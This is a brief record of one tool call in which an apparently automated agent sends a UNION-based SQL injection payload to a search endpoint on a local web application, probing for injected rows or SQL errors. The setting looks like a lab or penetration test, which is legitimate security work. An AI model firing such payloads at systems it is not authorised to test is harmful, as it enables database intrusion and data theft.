# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when HTTP 200 response returned; observe if UNION SELECT with matching columns and a known existing search term produces any injected rows or SQL error","directly_call_identifier":"test_sqli_union_with_existing_term","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"search=test' UNION SELECT null,null,null,null,null--","content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_search.php"}}
```

